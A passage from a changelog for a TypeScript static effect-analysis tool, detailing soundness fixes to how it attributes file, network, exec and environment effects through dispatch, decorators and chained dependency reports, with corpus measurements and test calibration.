  ≥1 firing for 134 of those files (max 16). Both calibrated by doing the edit: predicted 2 and 6, measured
  2 and 6 (citty, git-js); the pre-⟨0.40⟩ build gave 0 on both.
- ⚠ REPORT KEYS (SOUNDNESS R944): a unit with no name of its own is keyed by ANCHOR PATH + ORDINAL, not by
  character offset. `<structural>@N.m`, `<callable>@N`, `<decorator>@N`, `<decorator-arg>@N` and
  `defineProperty(…).get [computed@N]` used `node.getStart()`, so any edit above them in the same file — a
  comment line — renamed them, and under ⟨0.40⟩'s AS-EFF-005 a renamed effectful unit fires (git-js: 6
  firings from one comment line). They are now `<structural>@<enclosing/named/decls>#<k>.m` etc.: the names
  of the enclosing named declarations, then a 1-based ordinal among same-shape nodes (same member name, for a
  structural member) under that path in the same module. Stable across any edit outside those enclosing
  declarations. Unique by construction, plus a claim check that falls back to the offset spelling rather
  than ever merging two units; a seeded collision fixture keeps 16 of 16 units apart, and fuses them to 6
  with the path forced constant and the check removed. Every such key in an existing report or baseline is
  renamed by this build. Over the pinned 28-entry roster: 4,403 positional units renamed, 0 other keys
  touched; every one pairs 1:1 with its old key by source position, and every report row and callgraph is
  byte-equal once old keys are mapped to new (0 `inferred` changes). The `hash` of `<callable>`,
  `<decorator>` and `<decorator-arg>` units changes with the key; `<structural>` hashes do not.
- ⚠ STRICTER: a dispatch now reaches EVERY override below the body it resolved to, not one level of them
  (SOUNDNESS R871, R872). Five readers answered "which bodies can `x.m()` run?" separately and disagreed in
  one report; they now share one answer (`overrideDescent` / `memberDispatchBodies` / `implMemberBodies`).
  R871: `Base.m <- Mid.m <- Leaf.m`, a `Base`-typed `b.m()` never reached `Leaf.m` (methods AND accessors).
  R872: `BaseO implements I` + `SubO extends BaseO` overriding `m` — an `I`-typed `i.m()` read `inferred: []`
  in the in-scan arm, in obligation 3's local join, in the producer's published `pkg#I.m` union (so a CHAINED
  consumer lost the effect too) and in the coercion CHA (`${i}` running SubO's `toString`). All EXECUTED, all
  at `deny <E>` exit 0 before. Real code: 8 nest units read `[]` on core dispatch paths —
  `RouterResponseController.apply` now carries the `ExpressAdapter`/`FastifyAdapter.reply` Clock/Env (its
  `deny Env` and `deny Unknown` go 0 → 1), `NestApplication.createServer` gains Net. Receiver-subtree scoping
  is unchanged (a `Mid`-typed receiver never reaches a sibling's override). Each reader keeps the fan-out
  bound it had, over the count it had, so no edge that exists today becomes a bare `Unknown`; a class family
  whose TRANSITIVE size passes 12 now also discloses `Unknown[dispatch:…]` beside its edges.
  Over the pinned 28-entry roster: 561 rows gain an effect (531 gain only Net — 524 in rxjs — every one already
  carrying `Unknown`), 28 `interfaceUnion` rows are added, 3 union rows are dropped because the real row under
  the same key now carries everything they did, and 25 rows gain a `dispatch:` reason.
- ⚠ STRICTER for a chained consumer, and a hedge resolved in-scan: an interface implementor whose member is
  INHERITED (`class ImplX extends BaseX implements I {}`) now answers with the inherited body and the overrides
  of it in its own subtree (SOUNDNESS R872, inherited half). The producer's published `pkg#I.m` union used to
  contribute NOTHING for such an implementor, so beside an effectful sibling it claimed the sibling's effects
  as the whole answer — a chained consumer's `deny Fs` and `deny Unknown` both exited 0 over a program that
  writes (EXECUTED). In-scan, the same implementor was a disclosed `Unknown[dispatch:…]`; it now resolves.
  Where no body can be named (a dependency base, a mixin heritage) the hedge stays, and the producer's union
  now discloses it too; an OPTIONAL member a fully-local implementor provably lacks contributes nothing.
  Expect `deny Unknown` 1 → 0 where the hedge was the only `Unknown`: over the pinned roster 6 rows (rollup's
  `addExportedVariables` family), all resolved to genuinely pure bodies; 241 `dispatch:` reasons are withdrawn,
  every one now answered by an edge into a body of that member; 10 union rows are added (one, xstate's
  merged-declaration `SimulatedClock.start`, is a new `Unknown`), 2 Unknown-only union rows are withdrawn.
- Fewer fabrications: `super.m()` / `super.v` no longer fan out to overrides. `super` names one body; the
  in-scan arms charged the caller with every override in `super`'s subtree, including a SIBLING class's —
  socket.io's uWS `Polling.onClose` (`super.onClose()`) was charged the HTTP `Polling.onClose`'s Net. Over the
  roster this removes 264 call edges in 103 units, every one sitting on a `super.<member>` site; 8 rows lose
  a concrete effect they could not perform. Expect `deny <E>` over such a unit to go 1 → 0.

- ⚠ STRICTER, with a CHAINED dependency report: a call on a dependency's NON-FINAL class now carries the
  overrides in that dependency's own subclasses (SOUNDNESS R867, conformance PART 94). `f(b: BaseO) {
  b.m() }`, executed with the dependency's `SubO` whose `m` reads the environment, read only `BaseO.m`'s
  `['Fs']` once chained — `deny Env` and `deny Env Unknown` both exited 0 on the unit and on its caller,
  while the same source scanned as one tree read `['Env','Fs']`. A producer now publishes, under the
  overridden method's own key (`pkg#BaseO.m`), an `interfaceUnion: true` row over the base body and EVERY
  override down the hierarchy, transitively; a package overriding a DEPENDENCY's class publishes its
  overrides under the OWNER's key (`dep#BaseO.m`), as ⟨0.39⟩ obligation 2 does for interfaces. Instance
  methods only — `#private` names and statics never union. Past 12 overrides, or with one this scan could
  not name, the row is `Unknown` + `dispatch:` rather than a guess. Expect `deny <E>` over such a call to go
  0 → 1, on the caller too. Producer side: a report gains these rows (166 over the 28-entry pinned roster,
  0 real rows changed, 0 removed); they are noted, never gated, at the producer.
- ⚠ STRICTER, chained or not: a call resolving to a dependency's class method now also reaches THIS scan's
  own overrides of it (`class Mine extends dep.BaseO { m(){…} }`), scoped to the receiver's static class and
  never through `super.m()`. Unchained, the owner's `invisible` disclosure stays beside the new effect.
- Not weaker anywhere: where a chained key is answered ONLY by such union rows (an `abstract` member, or an
  owner that is not itself chained), the pre-existing `Unknown[dispatch:…]` / `invisible: [owner]` is kept
  and the union's effects are added beside it.

## [0.39.3] — 2026-09-30

**Upgrading from 0.39.2 — gates that can flip:**
- ⚠ STRICTER: a module or function that applies a LOCAL decorator, or contains a `static {}` block, now
  carries that code's effects (R782/R785) — `deny Fs <module>`, `deny Fs <fn>` and layer gates such as
  `deny Fs src.domain` can go 0 → 1. On a codebase that defines its own decorators (NestJS's own repo:
  +2.0% `Unknown`), `deny Unknown <module>` can also flip.
- ⚠ STRICTER: `fs-extra`'s two-path verbs and promisified node verbs (`promisify(fs.copyFile)`,
  `promisify(dns.lookup)`, `promisify(crypto.generateKeyPair)`) are now read correctly, so a masking
  `allow Fs`/`allow Net` rule can go 0 → 1 and `deny Rand` can go 0 → 1 (R800/R801).
- ⚠ LOOSER, correctly: an `allow Fs` rule over a function that writes one allowed path and then uses an
  fd through a promisified verb (`fse.write(fd, …)`) no longer fails (R801) — the same answer 0.39.2
  already gave the plain `fs.write(fd)` spelling.
- ⚠ STRICTER: a local interface extending a DEPENDENCY's interface now reaches that dependency's
  implementors (R521), so `deny <E>` over a call through `LocalSub` can go 0 → 1.
- ⚠ STRICTER, with a CHAINED dependency report: κ no longer pre-empts the dependency's own answer
  (R696/R697), so `deny Exec` (and any effect the dependency performs) can go 0 → 1.
- ⚠ STRICTER: reflective invokes and element-access references reach their target (R587) — scoped
  `deny Fs <fn>` and `pure <fn>` can go 0 → 1 across the fifteen spellings that entry lists.
- ⚠ STRICTER: an interface member passed as a value (R558), a κ whole-module rule that used to stop the
  implementor join (R560), and a call through a foreign interface's index signature (R524) now carry
  their implementors' effects or `Unknown` — `deny <E>` and `deny Unknown` can go 0 → 1.
- ⚠ STRICTER: a local implementor reached through a receiver a LIBRARY produced is disclosed as
  `Unknown` (`dispatch:`) rather than charged (R574) — against 0.39.2, where no join ran there at all,
  `deny Unknown <fn>` can go 0 → 1.

- ⚠ **SOUNDNESS R521 — A LOCAL INTERFACE EXTENDING A DEPENDENCY'S INTERFACE NOW REACHES THAT DEPENDENCY'S
  IMPLEMENTORS** (`fc5007e`). Neither structural-implementor walker crossed the local/foreign boundary, so
  `interface LocalSub extends dep.MethodShaped` published nothing and a call through `LocalSub` read pure over
  code that performs the effect. The climbers now hand a publishable foreign super to the foreign walker.
  EXECUTED on a hand-built dependency and on real `@apollo/server` typings: `deny Fs` 0 → 1 on the
  dispatching unit and its caller; a pure-bodied `LocalSub` stays pure.

- ⚠ **SOUNDNESS R782 + R785 — CLASS-DEFINITION-TIME WORK IS NOW WIRED FROM THE UNIT THAT EVALUATES THE CLASS.**
  A decorator application, a decorator argument and a `static {}` block run when the enclosing body reaches
  the class — eagerly, inline, once per evaluation — but each was a ROOT unit nothing edged to.
  `function mk() { @Deco class Y {} return Y }` read PURE while writing on every call, and the README's layer
  gate `deny Fs src.domain` exited 0 over an `infra` decorator applied to a `domain` class. A new edge pass
  (after `visitCalls`) adds, from `enclosing(cls.parent)` — OUTSIDE the whole class, so a method decorator is
  never charged to `X.constructor` (`174f3cb`'s fabrication) — an edge to the decorator's own application,
  the factory call, the `<decorator-arg>@N` unit and every `<static-init>` unit; LOCAL BODIED targets only.
  **Still open:** a decorator imported from a package is still not charged to the module (SOUNDNESS R64
  shape 3), and static field initialisers, `extends mixin()` heritage and computed member keys are
  unmeasured (R815). EXECUTED ground truth, gates on unit AND caller, red on
  `fc5007e` and green here. **Verdicts move:** conformance PART 81 `defect-anon-direct-gate` and
  `ctrl-named-untouched-gate`, and PART 82 `defect-shape1/2-*-gate`, go `count:1` → `count:2` (`<module>`
  now carries the effect). Corpus A/B (`bin/corpus-ab.py`, 28-entry pinned ts roster, pre = the R801 build):
  ADDED 111, REMOVED 0, CHANGED 42, no element lost in any changed row; REACH 1,487 edges (nest 1,389,
  rxjs 88, socket.io 8, vitest 2). Buckets: 3 rows gain a CONCRETE effect (nest `tcp-tls` controller
  `<module>` Fs — a `@Client({ … fs.readFileSync(ca) })` argument; two nest `app.module` `<module>`s
  Clock/Env inherited from `ClientsModule.registerAsync` in a `@Module` argument — all three edges traced to
  class-definition-time evaluation); 113 rows newly carry `Unknown` = **0.29% of 39,396 analysed units**
  (nest 110 of 5,448 = 2.0%, because nest's own decorators are LOCAL in its own repo; the dominant reason is
  `Inject`/`Optional`'s pre-existing `callback:opaque-iterable`).

- ⚠ **SOUNDNESS R800 + R801 — A MEMBER TABLE IS ONLY AS GOOD AS THE TOKEN IT IS HANDED.** (R801) Every
  promisified overload in @types/node is `namespace <verb> { function __promisify__ }` and fs-extra types
  its `copyFile`/`write`/… through it, so the member token read `__promisify__` and every member-keyed table
  missed: `FS_TWO_PATH_MEMBERS` (silent), `NET_ESTABLISHING` (`promisify(dns.lookup)(h)` beside a benign
  literal certified `allow Net`), `FS_USE_VERBS` (a FALSE FAILURE on `fse.write(fd)`), and κ's own member
  regexes (`promisify(crypto.generateKeyPair)` read PURE — a fourth direction the row did not name).
  `declMemberToken` recovers the verb from the enclosing namespace at the ONE site the token is minted.
  (R800) Which positions are paths is now read from the resolved SIGNATURE (first two parameters both
  path-typed: `PathLike`, `string | URL`, `string`), OR-ed with the kept list; enumerated over all 230
  callable `fs`/`fs-extra` exports it reproduces the node list exactly (10/10, 0 extra) and adds exactly
  fs-extra's 12 two-path verbs. Corpus A/B (pre = `fc5007e`): ADDED 0, REMOVED 0, CHANGED 3 (rxjs rows
  gaining `fs:["write"]` from a promisified `writeFile`, audited genuine); REACH 7 token recoveries on 3
  entries; the two-path arm reached **0** — fs-extra is imported only by `pnpm` and `xstate/examples`,
  neither dependency-installed (R767) — so that half is SAFETY-ONLY on this corpus and rests on the fixtures.

- **SOUNDNESS R702 (instrument) — `ci/shard-check.sh` WAS RED BECAUSE ONE TOP-LEVEL BLOCK WAS `{` INSTEAD
  OF `if (blk()) {`.** No report bytes and no gate verdict move; this is the test harness. The row recorded
  4 shards running **3,094** assertions against **3,073** unsharded, a delta of **+21**, and read it as a
  filter bug. It is the OPPOSITE direction: a block that never calls `blk()` is claimed by no shard's
  filter and therefore runs in **every** shard. **Measured by diffing the per-shard `ok` names rather than
  the totals** — 7 names appear in all four shards, 0 names are missing from all four, and 7 × 3 = 21 closes
  the arithmetic exactly. The block was the SOURCE-HYGIENE CENSUS (6 `check` sites, one in a 2-iteration
  loop = 7 assertions). shard-check's own message leads with *"a block is claimed by no shard"*, which is why
  the number looked like a lost block for as long as it did.

  **A NEW `npm test` GATE, because shard-check costs ~25 minutes and is in no workflow.** Four assertions
  parse `test.mjs` with `ts.createSourceFile` (never a regex — the SHARDING comment records a `{`-at-column-0
  census that desynced on backticks and counted 96 of 175) and assert: no bare top-level block, every
  `check(` call lexically inside a gate, every `blk()` call IS a gate condition (the mirror direction, where
  the totals still balance and shard-check is blind), and a vacuity floor of ≥200 gates found. Calibrated by
  injecting a bare block and a stray `blk()`: **3 FAIL, exit 1**, with the vacuity floor staying green, which
  is the property it asserts. This does not retire `ci/shard-check.sh` — that still covers a modulus error
  inside `blk()` itself — it covers the case that actually happened, in ~1s, in the suite CI runs.

- ⚠ **SOUNDNESS R696 / R697 — κ PREEMPTED THE CHAINED DEPENDENCY REPORT: TWO `!eff` GUARDS, AND WHEREVER
  THE CLASSIFIER HAD A RULE FOR THE PACKAGE, THE DEPENDENCY'S OWN PUBLISHED ROW WAS NEVER READ.** The ts
  half of candor-spec **R692** — the cross-engine rule that *a consumer must never read MORE CERTAINTY than
  the report it was handed, and a local answer must UNION with a chained row rather than replace or preempt
  it.* Sibling of candor-java **R685** (`crossDepJoin` gated on `effect == null`) and candor-rust **R690**.
  Both are in `scan.mjs`'s CallExpression arm:

  - **R696 — the CANDOR_DEPS join** (`if (!eff && crossDeps.size > 0 …)`). κ's whole-module rules make this
    the common case, not a corner: `axios|got|node-fetch|undici|ws|socket.io|nodemailer`→Net,
    `winston|pino|bunyan|npmlog`→Log, `pg|mysql2|mongodb|ioredis|redis|sqlite3|knex`→Db,
    `execa|cross-spawn|shelljs`→Exec, `fs-extra|graceful-fs|rimraf|glob|chokidar`→Fs. `eff` was truthy for
    **every member** of every one of those, so the chained entry under that exact hash was skipped and κ's
    one effect was published as the whole answer.
  - **R697 — the unanswerable-KEY disclosure** (`if (!eff && !inheritedFromDep …) disclosureTail(…)`). Where
    the chained report carried no entry for the key — an `abstract` member, an interface member with no
    implementor in the dependency — the `Unknown[dispatch:<pkg>.<Owner>.<member>]` hedge fired when κ had no
    rule and **nothing at all** when it did. κ's rule says what the PACKAGE does; it never says which
    IMPLEMENTATION runs behind an abstraction member, which is the only question that arm asks.

  **MEASURED ON REAL CODE, one variable held apart.** The corpus's real **got 14.4.1** scanned into a report
  (`got#Request.flush → ['Clock','Net','Unknown']`, `unresolved: true`, four reason classes) and chained
  against a consumer doing `r.flush()`:

                                       src.m.go row                       deny Clock    deny Unknown
      report named `gotx` (κ silent)   ['Clock','Net','Unknown'] unres:T   exit 1        exit 1
      report named `got`  (κ → Net)    ['Net']                  unres:F   exit 0        exit 0

  Byte-identical report content; only `package`/hash-prefix renamed so κ stops matching. The consumer was
  publishing `unresolved: false` over a row whose producer published `unresolved: true`.

  **AND THE ONE-TREE CONTROL, which is what makes it a contradiction rather than a preference** (the method
  that settled java R685): measure one program as ONE TREE, then split it across a scan boundary and measure
  again. Twelve shapes, each built twice from the *same* dependency source — vendored in-tree behind a
  tsconfig `paths` mapping so the import specifier never changes, versus scanned alone with its `tsc -d`
  declarations in the consumer's `node_modules` and chained. `deny Exec`, scoped to the consumer unit:

      shape                                        ONE TREE   chained, κ-silent   chained, κ-covered (pre-fix)
      plain class method                           ['Exec']   ['Exec']            ['Log']   ← exit 1 → 0
      dep interface, dep impl, via the interface   ['Exec']   ['Exec']            ['Log']   ← exit 1 → 0
      `import type` of the dep interface           ['Exec']   ['Exec']            ['Log']   ← exit 1 → 0
      abstract class member                        ['Exec']   Unknown[dispatch:]  ['Log']   ← exit 1 → 0
      callback property on a dep type              ['Exec']   ['Exec']            ['Log']   ← exit 1 → 0
      generic constrained to a dep interface       ['Exec']   ['Exec']            ['Log']   ← exit 1 → 0
      index signature on a dep type                Unknown    Unknown[callback:]  ['Log']   ← exit 1 → 0
      bare function export                         ['Exec']   ['Exec']            ['Log']   ← exit 1 → 0
      dep interface the dep does NOT implement     —          Unknown[dispatch:]  ['Log']   ← R697 only
      constructor / implicit coercion / HOF-ref    ['Exec']   ['Exec']            ['Exec']  (immune)

  Same source, two answers. **`deny Exec Unknown` was green too — no policy form caught it**, which is what
  makes it the cardinal sin rather than a precision row. The three immune shapes go through
  `chargeExternalDecl`, which was never `!eff`-gated. (The last R697 row has no meaningful ONE-TREE cell:
  its consumer-side implementor is deliberately pure, so the decisive axis there is κ-silent vs κ-covered
  *within* the split arm, with the chained report byte-identical but for its name.)

  **AND THE SHAPE THAT MATTERS MOST IN PRACTICE IS THE `@types` ONE**, because κ's tables are keyed on the
  RUNTIME name while a typed consumer resolves into `@types/<pkg>`: a `pg` dependency typed through
  `@types/pg`, its report carrying `pg#Pool.query → ['Exec']`, read `['Db']` pre-fix and `['Db','Exec']`
  after, `deny Exec src.m.go` exit 0 → 1. `tsc -p … --noEmit` exit 0 on the fixture (§E3 — a control
  asserting an absence must compile and run first).

  **PURELY ADDITIVE, and that is why it is a patch and not a ruling.** `applyDepHit` only ever calls
  `rec.*.add`, so κ's own charge is never removed and no row can lose an effect — the union §2's chained
  join asks for. `disclosureTail` takes a `kappaAnswered` flag rather than re-deriving
  `kappaKnows(pkg, member)` (κ is asked with `kMod`, which is not always `mod`, and a second spelling of one
  fact is §G), and the LEDGER arm — the one arm that IS κ's question — stays suppressed.

  **THE BLAST RADIUS, AND THE ONE UNCHAINED CASE IT DOES INCLUDE.** R696 needs `crossDeps.size > 0` and
  R697's disclosure arms need `depCoveredPkgs`, so a scan that chained nothing cannot reach either. But the
  funnel's FIRST arm is the SPEC §5.1 `candorEffects` manifest, and that is read from the package's own
  `package.json` whether or not anything was chained — so **"an unchained scan is byte-identical" would have
  been an over-claim**, and it is corrected here rather than discovered later: a κ-covered package that
  DECLARES effects κ's rule does not name now has that declaration unioned in, where κ's answer used to
  discard it. That is the same preemption one arm over, so it is a gain; it is pinned in both directions
  (a declared `['Fs']` is added beside κ's `Log`; a declared-pure `[]` does NOT remove κ's `Log`).

  **OVER-CHARGE CONTROL, `bin/corpus-ab.py` (never a fresh `ab.py`), UNCHAINED** — the 7 real TypeScript
  packages `bin/corpus.sh` drives for ts (axios chalk execa got hono zod zx), 620 rows, WIDE key, every
  field: `ADDED 0  REMOVED 0  CHANGED 0`, identical on all four keys and on the narrow `inferred` key.
  **REACH 0 hits, so THIS ARM IS SAFETY-ONLY and is recorded as such rather than as a measured cost of
  zero** (§E1 — R79/R85/R87/R92 all returned byte-identical over corpora that could not reach the branch).
  There is no ts roster that scans a κ-covered package into a report and chains it, so the reach evidence
  has to come from the chained fixtures, and it does:

  **REACH, instrumented on the changed branch and counted on the join's OUTCOME, not on branch entry**
  (`CANDOR_R696_REACH=1`; R574/R583 — a probe placed before the filter it is evidence for measures the
  filter's input). Real-got consumer: 1 contributing join, `1/0/0/0/0/0/0/0/0 → 3/0/4/1/0/0/0/0/0`, and
  `corpus-ab.py` pair mode over that fixture reports `ADDED 0 REMOVED 0 CHANGED 1`, bucket 1 (*absent/pure →
  CONCRETE effect, a scoped deny moves*) = 1 — **validated against the real gate rather than left as the
  tool's prediction**: `deny Clock src.m.go` exit 0 → 1.

  **PRICED on a real axios 1.7.2 consumer** (axios scanned to a report, chained, 7 hand-written consumer
  units): `ADDED 0 REMOVED 0 CHANGED 6`, **bucket 3 (a CONCRETE effect LOST) = 0**. Six of seven rows gain
  `Unknown` — pre-fix `['Net']`, post-fix `['Net','Unknown']` with `native:Axios.get`/`native:Axios.post`/…
  inherited from axios's own rows, plus one `dispatch:axios.AxiosStatic.create` from R697. Those Unknowns are
  **axios's own published answer** (`axios#Axios.get → ['Unknown']`, `unresolved: true`,
  `why: ['native:Axios.get']`), so pre-fix the consumer was certifying what the dependency had declared
  uncertain. The precision cost is real and it lands on chained scans of κ-covered packages; it is stated
  per-fixture because no corpus measures that configuration.

  **CALIBRATED (brief §1b).** Against pre-fix `scan.mjs` the four assertions that pin the fixes go RED —
  `['Log']` where `Exec` is required, both gates exit 0 — while every control stays green, including the two
  that guard the direction the change could over-reach in: a **CONCRETE** declared method of a covered
  package gains no `Unknown` (SPEC §2 rule 3's purity claim is left intact), and the UNCHAINED arm still
  reads `['Log']` alone. Post-fix: `test: 3122 passed, 0 failed (8 shards)`, `eslint` clean.

  **AND THE SAFETY ASSERTION IN THE DIFF GOT A FIXTURE RATHER THAN A SENTENCE** (§E2/§K — the comment
  explaining why something is safe is the highest-value line to attack; `assert-audit.sh` flagged this one).
  The claim is that R574's hazard does not carry over: THAT join guesses a LOCAL implementor of a foreign
  abstraction, where a receiver the package produced provably is not one, while this join reads the
  DEPENDENCY's own row for the member the checker resolved. Discriminating fixture (test.mjs §11h): the dep
  declares `Sink`, implements it as an `Exec` `DepSink` returned from `makeSink()`, and the consumer declares
  its own `Fs` `LocalSink` for the same interface — `const s = makeSink(); s.write(x)` gains the dependency's
  `Exec` beside κ's `Log` and does **not** gain the consumer's `Fs`. **The boundary, stated rather than
  overclaimed:** this join can still over-charge to the extent the dependency's own ⟨0.39⟩ obligation-2
  union over-approximates (a union naming a third package's implementor this receiver provably is not) —
  inherited from the producer's row, identical to what the pre-R696 `!eff` path already accepted on every
  κ-silent package, and an over-charge, never silence.

  **WHY IT SURVIVED R560, which is the same finding one guard over.** `d534b62` removed `!eff` from the
  obligation-3 LOCAL CHA join in this very `if` cascade and wrote *"NOT GATED ON `!eff`, AND THAT GUARD WAS
  THE WHOLE OF THE CARDINAL SIN"* above it. The two sibling `!eff` guards — five and eighty-five lines below,
  governing the CHAINED-boundary answers — were left. That commit even cites §9 (*the boundary is not drawn
  around the row's trigger*) for a different axis, the index-signature-vs-declared-member SPELLING, while
  the audit boundary it actually needed was *every other `!eff` in the same cascade*. One `grep -n '!eff'`
  over the function.

- ⚠ **SOUNDNESS R587 (R573) — THE REFLECTIVE-INVOKE FUNNEL AND THE ELEMENT-ACCESS REFERENCE ANSWERED
  NOTHING: FIFTEEN CALL SPELLINGS THAT PROVABLY WRITE A FILE, SILENT.** R573 is filed on five; the
  measurement found fifteen, and **the remedy the row names closes three of them.**

  MEASURED at `6a639e6`, one file, `tsc` exit 0 with the compile CHECKED rather than silenced (poison
  it → exit 2, remove the poison → exit 0), `analyzed.count` 31, **every body ground-truthed by
  RUNNING it under node 22.12 and watching the file appear** — all 25 arms wrote:

                          PLAIN     HOF-ref   .call / .apply / Reflect.apply   ELEM-ACCESS ref, call
      foreign index-sig   ['Fs']    ['Fs']    []      []      []               ABSENT   ABSENT
      local   index-sig   Unknown   ['Fs']    ABSENT  ABSENT  ABSENT           ABSENT   ABSENT
      foreign declared    ['Fs']    ['Fs']    ['Fs']  ['Fs']                   ABSENT   ABSENT
      local   declared    ['Fs']    ['Fs']    ABSENT  ABSENT                   ABSENT

  **Three causes, two sites.** (a) `chargeExternalDecl` runs `joinLocalImpls(recordDispatch(…))` and
  never `joinIndexSignatureImpls`, so the three FOREIGN index-signature reflective arms read `[]` —
  the cause R573 identifies. (b) `declIsLocal` keeps a LOCAL declaration out of that funnel entirely,
  so all five local reflective arms — index-signature **and declared-member, which R573 does not name
  at all** — reached nothing and their callers were ABSENT from `functions[]`, SPEC §2 rule 3's
  affirmative purity claim. (c) both the HOF-ref arm and the reflective arm gate on
  `isIdentifier || isPropertyAccess`, so every ELEMENT-ACCESS spelling was dropped before either join.

  **R573's stated remedy — "have `chargeExternalDecl` join the index signature" — cannot close (b) or
  (c), and is reported as a correction rather than followed.** That function receives no call-site
  expression, so it cannot supply the member name an index signature has no declaration to give, and
  it is unreachable for every local arm. The fix is `chargeMemberRefDispatch` — R558's own predicate,
  which already routes through `recordDispatch` / `joinLocalImpls` / `joinIndexSignatureImpls` — called
  from all three sites (§G: share, do not copy). **The local half was strictly worse than its own
  baseline before this:** `li.roll(n)` discloses `Unknown` and `deny Unknown` exits 1, while the
  identical body through `.call` was silent and the same rule exited 0.

  `refSlotDecl` is why (c) is more than a widened gate: **`checker.getSymbolAtLocation` returns
  undefined for an element access** — measured on all four arms, `d["roll"]` and `i["roll"]` alike — so
  widening the gate alone silently does nothing. A DECLARED member resolves through
  `getPropertyOfType`, an INDEX SIGNATURE only through `getIndexInfosOfType`. The call path had already
  learned this once; its dynamic-slot arm does the same lookup and its comment records that its own
  first draft asserted the opposite and was false.

  **⟨R574⟩ IS CARRIED ACROSS, NOT RE-DECIDED.** Where κ answered and the receiver is demonstrably the
  package's own product, the reflective spelling HEDGES (`Unknown` + `dispatch:` + `unresolved`)
  exactly as the CallExpression arm does, on the same `packageProducedReceiver` test behind the same
  `eff ?` gate. Without it this fix would have reintroduced R574's fabricated concrete effect at a new
  site. CONTROL 6 holds ONE variable — the call spelling — and asserts each reflective arm equals what
  its plain-call twin already answered: `libCall`/`libElem` hedge like `libPlain`; `letCall`,
  `parCall`, `propCall` keep the full charge like theirs. The denylist stays a denylist.

  **ONLY THE SCOPED POLICY FORM SEPARATES THESE ARMS (§F1), and all four were measured.** Blanket
  `deny Fs`, `deny Unknown` and `deny Fs Unknown` exit 1 on every arm before and after, because the
  structural implementor is independently reported — a suite gated on them would read as coverage of
  a change it cannot see. The 30 scoped rows move: **`deny Fs src.index.<fn>` and `pure src.index.<fn>`
  each 0 → 1 on all fifteen spellings.** The three blanket forms are kept as LABELLED
  cannot-discriminate controls.

  **A/B: `bin/corpus-ab.py`, 18 real TypeScript packages, 6,506 rows, wide key on every field —
  ADDED 0 / REMOVED 0 / CHANGED 0. REACH 0, so that half is SAFETY-ONLY and is recorded as such, not
  as a measured cost of zero** (corpus: axios, chalk, class-validator, execa, got, hono, ky, nest,
  neverthrow, ora, remeda, socket.io, superjson, ts-pattern, typeorm, valibot, zod, zx; pre arm a
  worktree at `6a639e6`, post arm this tree). The distinction R583 bought is what makes that honest:
  a throwaway BRANCH-ENTRY probe measured **42 entries across 7 packages → 0 joins**, and a syntax
  census found 71 `.call`/`.apply`/`Reflect.apply` sites in non-test `.ts` sources. So the shape is
  present in real library code and the JOIN is not, because the join needs a VISIBLE implementor in
  the same scan — **a consumer-side property that an 18-library corpus structurally cannot have.**
  That is the same reason R558's reach was 0 and R524's only 6.

  **RECALL HUNT, since the corpus could not reach it (§E1).** A consumer built against **socket.io
  4.7.5's own `DefaultEventsMap`** — the real published `.d.ts`, an index signature, with the
  application's own handler map as its implementor, `tsc` exit 0 with the compile checked, every body
  executed under node and observed to write:

      viaCall / viaApply / viaReflect   ['Net'] -> ['Fs','Net']      viaElemCall  ABSENT -> ['Fs','Net']
      viaElemRef                        ABSENT -> ['Fs']             viaPlain / viaRef  unmoved
      deny Fs src.index.<fn>            0 -> 1 on all five           R587-REACH  5 joins

  (the `Net` is R560's open κ-fabrication half, a ruling not a patch, and it is unchanged here.)

  **RED-CHECKED (§1b), and the controls discriminate.** With the three call sites disabled and the two
  node-kind gates restored, `node test.mjs --parallel` exits 1 with **42 R587 rows red and all 29
  CONTROL/FORM rows still green** — including `foreign/decCall`, the one reflective cell that already
  resolved at HEAD, which is why the defect list is stated per-arm rather than as one list:

      FAIL R587 [local/idxCall]: a reflective or element-access invoke carries its visible implementor's Fs — measured [] or ABSENT at 6a639e6
      FAIL R587 GATE [local/idxCall]: `pure src.index.idxCall` exits 1 — measured exit 0 at 6a639e6 over a body that writes a file
      FAIL R587 [local/decCall]: a reflective or element-access invoke carries its visible implementor's Fs — measured [] or ABSENT at 6a639e6
      FAIL R587 [foreign/idxElemRef]: …
      FAIL R587 CONTROL 6 [libCall]: …and that answer is the ⟨R574⟩ HEDGE — no fabricated Exec, and a real disclosure in its place
      FAIL R587 CONTROL 7 [probe] NOT A DEAD PROBE: the same shapes WITH a visible implementor still count
      test: 1 shard(s) did not report cleanly — treating the run as FAILED

  Restored: **3052 passed, 0 failed.**

  **NAMED RESIDUALS, not asserted away.** (i) An element access is admitted for the dispatch join
  ONLY — letting it fall through to the HOF arm's opaque-callback branch would hand a new `Unknown` to
  every `xs.map(fns[0])` whose holder resolves to nothing, which is the ecosystem-wide hedge ⟨0.39⟩
  priced and declined at 2.60% of functions. That boundary is a decision, and it is a soundness gap in
  the DISCLOSED direction, not a silent one. (ii) A COMPUTED key (`i[k].call(…)`) names no member and
  resolves nothing — pinned by a control, the same line R524 drew, and socket.io's own
  `this.sockets[fn].apply(…)` is a real instance of it. (iii) The HOF-ref site does not pass
  `hedgeOnly`; that is R558's shipped behaviour, untouched here, and the R574 question has never been
  asked of it.

- **INSTRUMENT — `R524-REACH` AND `R558-REACH` HAD THE SAME DEFECT, FOUND BY GREPPING THE MECHANISM
  RATHER THAN THE ROW (§9).** The audit boundary for R574's probe fix was deliberately not drawn around
  its own trigger. Both of the other reach marks in this file also fired on BRANCH ENTRY: `R524-REACH`
  whenever a foreign INDEX SIGNATURE resolved, `R558-REACH` whenever `recordDispatch` minted a key —
  both of which happen whether or not any implementor is visible, i.e. whether or not a join occurs.
  Measured on one file importing both spellings from a foreign package with NO local implementor of
  either: **1 hit each, both rows EMPTY, no join.** **Neither PUBLISHED figure was wrong** — R524's
  6 hits matched its 6 changed rows and R558's was 0 — so this is a LATENT instrument defect, recorded
  as one and not upgraded to a wrong number. All three marks now go through ONE `probeJoinReach`
  keyed on the join's returned outcome; three hand-placed call sites answering one question is the
  drift §G forbids. **Inert to reports and measured to be so:** `bin/corpus-ab.py` over the same 16
  packages, 1,730 rows, wide key — ADDED 0 REMOVED 0 CHANGED 0 — plus six fixtures byte-identical.
  **Both directions are gated,** because a silent instrument and a correct zero are the same bytes: the
  no-implementor file must emit ZERO and the with-implementor twin must still count.

- ⚠ **SOUNDNESS R574 — R560's JOIN CHARGED A LOCAL IMPLEMENTOR TO A RECEIVER THE LIBRARY PRODUCED.** An
  over-charge this repo introduced one day earlier. R560 removed the `!eff` guard so a κ whole-module
  rule could no longer SUPPRESS the ⟨0.39⟩ obligation-3 join — that fixed a real cardinal sin and is
